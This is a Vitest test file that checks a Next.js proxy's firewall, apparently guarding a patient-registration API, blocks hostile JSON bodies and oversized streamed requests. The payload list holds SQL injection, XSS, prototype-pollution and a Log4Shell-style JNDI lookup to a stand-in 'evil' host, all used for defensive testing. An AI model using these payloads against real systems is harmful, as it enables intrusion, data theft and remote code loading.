import fs from 'fs';
import path from 'path';
import { describe, expect, it } from 'vitest';
import { NextRequest } from 'next/server';
import { proxy } from '@/proxy';

const secret = 'body-waf-gateway-secret-0123456789abcdef';

function apiRequest(body: string): NextRequest {
  return new NextRequest('http://localhost:3000/api/patients/register', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body,
  });
}

describe('WAF request body inspection', () => {
  it('blocks SQLi, XSS and prototype pollution payloads in JSON bodies', async () => {
    const original = process.env.INTERNAL_GATEWAY_SECRET;
    process.env.INTERNAL_GATEWAY_SECRET = secret;
    try {
      for (const payload of [
        JSON.stringify({ name: "' UNION SELECT * FROM staff_users--" }),
        JSON.stringify({ notes: '<script>alert(1)</script>' }),
        JSON.stringify({ note: '__proto__: malicious' }),
        JSON.stringify({ q: '${jndi:ldap://evil}' }),
      ]) {
        const response = await proxy(apiRequest(payload));
        expect(response.status).toBe(403);
      }
    } finally {
      if (original === undefined) delete process.env.INTERNAL_GATEWAY_SECRET;
      else process.env.INTERNAL_GATEWAY_SECRET = original;
    }
  });

  it('enforces body budgets on chunked requests without Content-Length', async () => {
    const oversized = new Uint8Array(1024 * 1024 + 10);
    const stream = new ReadableStream<Uint8Array>({
      start(controller) {
        controller.enqueue(oversized);
        controller.close();
      },
    });
    const request = new NextRequest('http://localhost:3000/api/fhir/R4/Patient', {
      method: 'POST',
      body: stream,
      duplex: 'half',
    });
    const response = await proxy(request);
    expect(response.status).toBe(413);
  });

  it('keeps bounded inspection in the proxy module', () => {
    const source = fs.readFileSync(path.join(process.cwd(), 'src/proxy.ts'), 'utf8');
    expect(source).toContain('readBoundedBody(request, MAX_INSPECTED_BODY_BYTES)');
    expect(source).toContain('Malicious request body intercepted');
  });
});
